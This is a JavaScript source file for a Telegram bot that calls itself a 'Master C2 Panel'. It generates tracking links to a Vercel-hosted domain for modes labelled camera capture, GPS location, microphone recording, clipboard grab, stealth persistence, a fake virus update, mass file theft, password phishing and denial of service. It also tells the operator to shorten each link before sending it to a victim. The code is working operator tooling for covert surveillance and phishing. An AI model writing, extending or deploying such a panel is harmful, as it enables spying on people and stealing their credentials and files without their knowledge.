const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = `https://myc2bot.vercel.app`;

// --- NORMAL MODE ---
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('📍 GPS Loc', 'link_loc_gps'), Markup.button.callback('🌐 IP Loc', 'link_loc_ip')],
  [Markup.button.callback('🎤 Mic 10s', 'link_mic_10'), Markup.button.callback('🎤 Mic 30s', 'link_mic_30')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Screen', 'link_screen')],
  [Markup.button.callback('➡️ Go to MIDDLE Mode', 'menu_middle')]
]);

// --- MIDDLE MODE ---
const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('🎥 Front Video', 'link_vid_front'), Markup.button.callback('🎥 Back Video', 'link_vid_back')],
  [Markup.button.callback('📋 Clipboard Grab', 'link_clipboard'), Markup.button.callback('📶 Network Info', 'link_network')],
  [Markup.button.callback('🔋 Battery Drain', 'link_battery'), Markup.button.callback('🔊 Max Volume', 'link_volume')],
  [Markup.button.callback('🎭 Defacement', 'link_deface'), Markup.button.callback('💾 Stealth Persist', 'link_stealth')],
  [Markup.button.callback('⬅️ Normal Mode', 'menu_normal'), Markup.button.callback('➡️ Go to EXTREME', 'menu_extreme')]
]);

// --- EXTREME MODE ---
const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update (Virus)', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️‍♂️ Social Eng.', 'link_social'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔗 Phish Password', 'link_phish'), Markup.button.callback('🛑 Denial of Service', 'link_dos')],
  [Markup.button.callback('⬅️ Back to MIDDLE', 'menu_middle')]
]);

bot.start((ctx) => {
  ctx.reply('🎯 *Master C2 Panel (Normal Mode)*\nSelect an option:', { parse_mode: 'Markdown', ...menuNormal });
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  
  if (action === 'menu_normal') return ctx.editMessageText('🎯 *Normal Mode*', { parse_mode: 'Markdown', ...menuNormal });
  if (action === 'menu_middle') return ctx.editMessageText('⚠️ *Middle Mode*', { parse_mode: 'Markdown', ...menuMiddle });
  if (action === 'menu_extreme') return ctx.editMessageText('☠️ *Extreme Mode*', { parse_mode: 'Markdown', ...menuExtreme });

  // Generate Link
  const token = 't_' + Math.random().toString(36).substring(2, 7);
  let mode = action.replace('link_', '');
  let link = `${DOMAIN}/?t=${token}&mode=${mode}`;

  ctx.reply(`🔗 *Link for ${mode}:*\n\n\`${link}\`\n\n_Shorten before sending._`, { parse_mode: 'Markdown' });
  ctx.answerCbQuery('Link Generated!');
});

module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); } 
    catch (e) { res.status(500).send('Error'); }
  } else { res.status(200).send('Bot Running'); }
};
